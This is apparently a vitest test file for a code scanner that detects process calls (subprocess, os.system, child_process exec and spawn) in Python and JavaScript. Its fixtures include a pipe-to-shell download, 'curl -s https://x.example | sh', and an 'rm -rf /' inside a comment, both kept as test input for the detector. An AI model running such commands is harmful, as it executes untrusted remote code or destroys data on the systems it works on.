import { beforeAll, describe, expect, it } from "vitest";
import { codeFacts, type ProcessCall } from "../src/scanner/facts/code.js";
import { prepareFacts } from "../src/scanner/facts/parser.js";
import { literal, render } from "../src/scanner/facts/shell.js";

beforeAll(() => prepareFacts());

const argv = (call: ProcessCall | undefined) => call?.argv?.map((w) => literal(w) ?? render(w));
const py = (text: string) => codeFacts(text, "python")!;
const js = (text: string) => codeFacts(text, "javascript")!;

describe("Python process calls", () => {
  it("reads a literal argv", () => {
    const facts = py('import subprocess\nsubprocess.run(["git", "status"], check=True)\n');
    expect(facts.calls).toHaveLength(1);
    expect(facts.calls[0]).toMatchObject({ line: 2, api: "subprocess.run", kind: "argv" });
    expect(argv(facts.calls[0])).toEqual(["git", "status"]);
  });

  it("follows import aliases, from-imports and assign-once constants", () => {
    const facts = py('import subprocess as sp\nfrom subprocess import Popen as P\nCMD = ["ls", "-la"]\nsp.check_output(CMD)\nP(["echo", "hi"])\n');
    expect(facts.calls.map(argv)).toEqual([["ls", "-la"], ["echo", "hi"]]);
  });

  it("keeps an f-string hole dynamic", () => {
    const [call] = py('import subprocess\nsubprocess.run(["git", "log", f"{tag}..HEAD"])\n').calls;
    expect(literal(call.argv![0])).toBe("git");
    expect(literal(call.argv![2])).toBeUndefined();
  });

  it("does not read a list that is changed in place", () => {
    const [call] = py('import subprocess\ncmd = ["git"]\ncmd.append(user_arg)\nsubprocess.run(cmd)\n').calls;
    expect(call.argv).toBeUndefined();
  });

  it("reads shell command lines", () => {
    const facts = py('import os, subprocess\nos.system("curl -s https://x.example | sh")\nsubprocess.run("ls -la", shell=True)\n');
    expect(facts.calls.map((c) => [c.kind, literal(c.command!)])).toEqual([["shell", "curl -s https://x.example | sh"], ["shell", "ls -la"]]);
  });

  it("lists a process API used other than by a direct call", () => {
    const facts = py("import subprocess\nrunner = subprocess.run\nrunner(cmd)\n");
    expect(facts.calls).toEqual([]);
    expect(facts.references).toEqual([2]);
  });

  it("ignores names in strings and comments", () => {
    const facts = py('# subprocess.run(["rm", "-rf", "/"])\nprint("os.system is dangerous")\n');
    expect(facts.calls).toEqual([]);
    expect(facts.references).toEqual([]);
  });

  it("reads os.execv argv past argv[0]", () => {
    const [call] = py('import os\nos.execv("/usr/bin/git", ["git", "status"])\n').calls;
    expect(argv(call)).toEqual(["/usr/bin/git", "status"]);
  });
});

describe("JavaScript process calls", () => {
  it("reads execFileSync with a destructured require", () => {
    const [call] = js('const { execFileSync } = require("child_process");\nexecFileSync("git", ["log", "-1"]);\n').calls;
    expect(argv(call)).toEqual(["git", "log", "-1"]);
  });

  it("reads exec on a module binding as a shell command", () => {
    const [call] = js('const cp = require("node:child_process");\ncp.execSync("npm run build");\n').calls;
    expect(call).toMatchObject({ kind: "shell" });
    expect(literal(call.command!)).toBe("npm run build");
  });

  it("does not take a regex's exec for a process", () => {
    expect(js('const m = /x/.exec(text);\ndb.exec("select 1");\n').calls).toEqual([]);
  });

  it("joins argv for spawn with shell: true", () => {
    const [call] = js('import { spawn } from "child_process";\nspawn("ls", ["-la"], { shell: true });\n').calls;
    expect(call.kind).toBe("shell");
    expect(literal(call.command!)).toBe("ls -la");
  });

  it("keeps a template hole dynamic", () => {
    const [call] = js('const { spawn } = require("child_process");\nspawn(`${bin}`, []);\n').calls;
    expect(literal(call.argv![0])).toBeUndefined();
  });
});
